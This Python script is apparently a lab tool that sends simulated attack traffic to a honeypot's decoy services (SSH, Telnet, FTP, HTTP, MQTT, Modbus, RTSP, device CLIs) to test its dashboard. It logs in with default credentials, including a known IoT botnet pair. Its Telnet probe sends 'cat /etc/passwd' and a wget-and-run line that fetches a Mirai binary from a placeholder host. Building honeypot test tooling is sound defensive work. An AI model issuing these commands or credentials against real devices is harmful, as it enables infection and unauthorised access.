#!/usr/bin/env python3
"""Generate real decoy traffic against a running honeypot.

Defensive lab tool: it only talks to the ports this project publishes, and it
never sends a payload that gets stored and executed. Use it to prove that an
attack on the decoys reaches the dashboard.

    python3 scripts/attack_demo.py --host 192.168.10.20
    python3 scripts/attack_demo.py --host 127.0.0.1 --only cowrie,mqtt

Every probe is a fresh TCP/UDP connection, so each one produces a separate
event in data/logs/<decoy>/ and therefore a row in the dashboard.
"""

from __future__ import annotations

import argparse
import socket
import struct
import sys
import time

DEFAULT_PORTS = {
    "cowrie": 22,
    "telnet": 23,
    "ftp": 21,
    "http": 80,
    "proxy": 8080,
    "modbus": 502,
    "mqtt": 1883,
    "camera": 8001,
    "rtsp": 554,
    "switch": 8002,
    "switch-cli": 2223,
    "router": 8003,
    "router-cli": 2224,
}


def _say(message: str) -> None:
    print(f"[attack] {message}", flush=True)


def _read(conn: socket.socket, size: int = 1024) -> bytes:
    try:
        return conn.recv(size)
    except OSError:
        return b""


def probe_cowrie(host: str, port: int, timeout: float) -> str:
    """SSH banner + KEX failure: Cowrie records cowrie.session.connect."""
    try:
        with socket.create_connection((host, port), timeout) as conn:
            _read(conn)
            conn.sendall(b"SSH-2.0-libssh2_1.9.0\r\n")
            time.sleep(0.3)
            _read(conn)
        return f"ssh connect {host}:{port}"
    except OSError as exc:
        return f"ssh connect failed: {exc}"


def probe_telnet(host: str, port: int, timeout: float, username: str, password: str) -> str:
    """Full Telnet login with a default credential, then shell commands."""
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.settimeout(timeout)
            _read(conn)
            conn.sendall((username + "\r\n").encode())
            time.sleep(0.4)
            _read(conn)
            conn.sendall((password + "\r\n").encode())
            time.sleep(0.6)
            _read(conn)
            for command in (
                "uname -a",
                "cat /etc/passwd",
                "cd /tmp; wget http://203.0.113.9/bins/mirai.arm7 -O bot; chmod +x bot",
                "./bot",
            ):
                conn.sendall((command + "\r\n").encode())
                time.sleep(0.5)
                _read(conn)
        return f"telnet login {username}:{password} + 4 commands"
    except OSError as exc:
        return f"telnet probe failed: {exc}"


def probe_ftp(host: str, port: int, timeout: float) -> str:
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.settimeout(timeout)
            _read(conn)
            for line in (b"USER admin\r\n", b"PASS admin\r\n", b"LIST\r\n"):
                conn.sendall(line)
                time.sleep(0.3)
                _read(conn)
        return f"ftp login admin/admin on {port}"
    except OSError as exc:
        return f"ftp probe failed: {exc}"


def probe_http(host: str, port: int, timeout: float) -> str:
    body = b"username=admin&password=admin"
    request = (
        b"POST /cgi-bin/login.cgi HTTP/1.1\r\n"
        b"Host: " + host.encode() + b"\r\n"
        b"User-Agent: python-honeypot-probe\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\n"
        b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        b"Connection: close\r\n\r\n" + body
    )
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.sendall(request)
            _read(conn)
        return f"http admin login on {port}"
    except OSError as exc:
        return f"http probe failed: {exc}"


def probe_mqtt(host: str, port: int, timeout: float) -> str:
    client_id = b"sensor-probe-01"
    variable = b"\x00\x04MQTT\x04\x02\x00\x3c" + struct.pack(">H", len(client_id)) + client_id
    # MQTT remaining-length varint (single byte is enough here).
    packet = bytes([0x10, len(variable)]) + variable
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.sendall(packet)
            time.sleep(0.3)
            _read(conn)
        return f"mqtt anonymous connect on {port}"
    except OSError as exc:
        return f"mqtt probe failed: {exc}"


def probe_modbus(host: str, port: int, timeout: float) -> str:
    # MBAP header + Read Holding Registers (function 3)
    packet = b"\x00\x01\x00\x00\x00\x06\x01\x03\x00\x00\x00\x02"
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.sendall(packet)
            time.sleep(0.3)
            _read(conn)
        return f"modbus read holding registers on {port}"
    except OSError as exc:
        return f"modbus probe failed: {exc}"


def probe_rtsp(host: str, port: int, timeout: float) -> str:
    """Real RTSP handshake: OPTIONS then DESCRIBE on the camera."""
    ok = 0
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.settimeout(timeout)
            for request in (
                f"OPTIONS rtsp://{host}/axis-media/media.amp RTSP/1.0\r\nCSeq: 1\r\nUser-Agent: python-probe\r\n\r\n",
                f"DESCRIBE rtsp://{host}/axis-media/media.amp RTSP/1.0\r\nCSeq: 2\r\nAccept: application/sdp\r\n\r\n",
            ):
                conn.sendall(request.encode())
                time.sleep(0.3)
                if _read(conn):
                    ok += 1
        return f"rtsp options+describe on {port} ({ok}/2 responses)"
    except OSError as exc:
        return f"rtsp probe failed: {exc}"


def probe_cli(host: str, port: int, timeout: float, username: str, password: str, label: str) -> str:
    """Telnet CLI login plus the two commands that matter on a network device."""
    try:
        with socket.create_connection((host, port), timeout) as conn:
            conn.settimeout(timeout)
            _read(conn)
            conn.sendall((username + "\r\n").encode())
            time.sleep(0.4)
            _read(conn)
            conn.sendall((password + "\r\n").encode())
            time.sleep(0.6)
            _read(conn)
            for command in ("enable", "show version", "show running-config", "show interfaces"):
                conn.sendall((command + "\r\n").encode())
                time.sleep(0.4)
                _read(conn)
        return f"{label} cli login {username}:{password} + 4 commands on {port}"
    except OSError as exc:
        return f"{label} cli probe failed: {exc}"


def main() -> int:
    parser = argparse.ArgumentParser(description="Probe the honeypot decoys (lab only)")
    parser.add_argument("--host", required=True, help="honeypot IP")
    parser.add_argument("--timeout", type=float, default=4.0)
    parser.add_argument("--username", default="root")
    parser.add_argument("--password", default="vizxv")
    parser.add_argument(
        "--only",
        default="cowrie,telnet,ftp,http,mqtt,modbus,camera,rtsp,switch,router",
        help=(
            "comma-separated probes: cowrie,telnet,ftp,http,proxy,mqtt,modbus,"
            "camera,rtsp,switch,router"
        ),
    )
    args = parser.parse_args()

    wanted = {name.strip().lower() for name in args.only.split(",") if name.strip()}
    results: list[str] = []

    if "cowrie" in wanted:
        results.append(probe_cowrie(args.host, DEFAULT_PORTS["cowrie"], args.timeout))
    if "telnet" in wanted:
        results.append(
            probe_telnet(
                args.host, DEFAULT_PORTS["telnet"], args.timeout, args.username, args.password
            )
        )
    if "ftp" in wanted:
        results.append(probe_ftp(args.host, DEFAULT_PORTS["ftp"], args.timeout))
    if "http" in wanted:
        results.append(probe_http(args.host, DEFAULT_PORTS["http"], args.timeout))
    if "proxy" in wanted:
        results.append(probe_http(args.host, DEFAULT_PORTS["proxy"], args.timeout))
    if "mqtt" in wanted:
        results.append(probe_mqtt(args.host, DEFAULT_PORTS["mqtt"], args.timeout))
    if "modbus" in wanted:
        results.append(probe_modbus(args.host, DEFAULT_PORTS["modbus"], args.timeout))
    if "camera" in wanted:
        results.append(
            probe_http(args.host, DEFAULT_PORTS["camera"], args.timeout)
            .replace("http admin login", "camera http admin login")
        )
    if "rtsp" in wanted:
        results.append(probe_rtsp(args.host, DEFAULT_PORTS["rtsp"], args.timeout))
    if "switch" in wanted:
        results.append(
            probe_cli(
                args.host, DEFAULT_PORTS["switch-cli"], args.timeout, "admin", "admin", "switch"
            )
        )
    if "router" in wanted:
        results.append(
            probe_cli(
                args.host, DEFAULT_PORTS["router-cli"], args.timeout, "admin", "admin", "router"
            )
        )

    for line in results:
        _say(line)
    _say("done — open http://%s:8000/ and check Live Feed" % args.host)
    return 0 if results else 1


if __name__ == "__main__":
    sys.exit(main())
